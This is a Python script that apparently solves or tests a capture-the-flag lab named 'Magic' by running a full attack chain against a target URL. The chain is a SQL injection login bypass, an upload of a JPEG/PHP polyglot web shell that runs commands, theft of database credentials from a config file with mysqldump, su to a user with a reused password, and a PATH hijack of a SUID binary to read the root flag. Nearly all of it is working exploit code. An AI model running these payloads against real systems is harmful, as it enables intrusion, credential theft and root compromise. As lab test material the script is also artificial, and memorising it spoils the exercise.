#!/usr/bin/env python3
"""Exercise the real Magic HTTP-to-user-to-root attack path from an external client."""
import os
import re
import shlex

import requests

BASE = os.environ.get("TARGET_URL", "http://magic-target").rstrip("/")
EXPECTED_WEB = os.environ["EXPECTED_WEB_FLAG"]
EXPECTED_USER = os.environ["EXPECTED_USER_FLAG"]
EXPECTED_ROOT = os.environ["EXPECTED_ROOT_FLAG"]

def require(condition, message):
    if not condition:
        raise AssertionError(message)

session = requests.Session()
response = session.get(BASE + "/", timeout=20)
require(response.status_code == 200 and "Image archive" in response.text, "Public gallery is unavailable")

# The original login query concatenates both fields. This boolean injection must
# create the authenticated session without knowing the admin password.
login = session.post(
    BASE + "/login.php",
    data={"username": "admin' OR '1'='1' -- ", "password": "not-the-password"},
    allow_redirects=False,
    timeout=20,
)
require(login.status_code in (302, 303) and "upload.php" in login.headers.get("Location", ""), "SQL injection did not bypass login")
upload_page = session.get(BASE + "/upload.php", timeout=20)
require(upload_page.status_code == 200 and "Add a photograph" in upload_page.text, "Authenticated upload page is unavailable")
print("PASS: unauthenticated SQL injection login bypass")

# Keep a genuine image header so exif_imagetype accepts the upload. The PHP
# payload follows the image data; .htaccess handles the embedded .php suffix.
photo = session.get(BASE + "/assets/images/pic01.jpg", timeout=20)
require(photo.status_code == 200 and photo.content.startswith(b"\xff\xd8\xff"), "Seeded JPEG is unavailable")
polyglot = photo.content + b"\n<?php if (isset($_GET['cmd'])) { passthru($_GET['cmd']); } ?>"
upload = session.post(
    BASE + "/upload.php",
    files={"image": ("magic.php.jpg", polyglot, "image/jpeg")},
    timeout=30,
)
require(upload.status_code == 200 and "Upload complete" in upload.text, "PHP/JPEG polyglot upload was rejected")
shell_url = BASE + "/images/uploads/magic.php.jpg"

def web_command(command):
    result = session.get(shell_url, params={"cmd": command}, timeout=30)
    require(result.status_code == 200, "Uploaded PHP handler returned HTTP " + str(result.status_code))
    return result.text

identity = web_command("id")
require("www-data" in identity, "Uploaded PHP did not execute as www-data")
web_flag = web_command("cat /var/www/Magic-private/web.flag")
require(EXPECTED_WEB in web_flag, "Web Flag could not be read through the uploaded PHP shell")
print("PASS: real image upload reaches PHP execution as www-data and reads Web Flag")

# Recover the database account from the readable application configuration,
# then use mysqldump (the interactive mysql client is intentionally absent).
database_config = web_command("cat /var/www/Magic/db.php5")
db_user_match = re.search(r"\$dbUsername\s*=\s*'([^']+)'", database_config)
db_pass_match = re.search(r"\$dbUserPassword\s*=\s*'([^']+)'", database_config)
require(db_user_match and db_pass_match, "Database credentials were not recoverable from the application config")
db_user, db_password = db_user_match.group(1), db_pass_match.group(1)
dump_command = (
    "mysqldump --no-create-info --skip-extended-insert "
    f"-u {shlex.quote(db_user)} -p{shlex.quote(db_password)} Magic login 2>&1"
)
dump = web_command(dump_command)
admin_password_match = re.search(r"\(1,'admin','([^']+)'\)", dump)
require(admin_password_match, "mysqldump did not expose the seeded admin credential")
user_password = admin_password_match.group(1)
print("PASS: application DB credentials and reused system-account password recovered")

# Follow the original host route: use su from the www-data shell, then exploit
# the root-owned SUID sysinfo binary's PATH-based popen calls.
inner = """set -eu
echo '[theseus identity]'
id
echo '[User Flag]'
cat /home/theseus/user.txt
mkdir -p /tmp/magic-path
printf '%s\\n' '#!/bin/sh' 'id' '/bin/cat /root/root.txt' > /tmp/magic-path/lshw
chmod 0755 /tmp/magic-path/lshw
echo '[SUID sysinfo]'
PATH=/tmp/magic-path:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin /bin/sysinfo
"""
su_command = "su -s /bin/bash -c " + shlex.quote(inner) + " theseus"
pty_command = (
    "printf '%s\\n' " + shlex.quote(user_password)
    + " | script -q -e -c " + shlex.quote(su_command) + " /dev/null"
)
privilege_output = web_command(pty_command)
require("theseus" in privilege_output and EXPECTED_USER in privilege_output, "su did not reach theseus or the User Flag was unreadable")
require("uid=0(root)" in privilege_output and EXPECTED_ROOT in privilege_output, "SUID PATH hijack did not execute as root or read the Root Flag")
print("PASS: www-data -> theseus -> SUID PATH hijack -> root Flag")
print("PASS: complete Magic external-player attack chain")
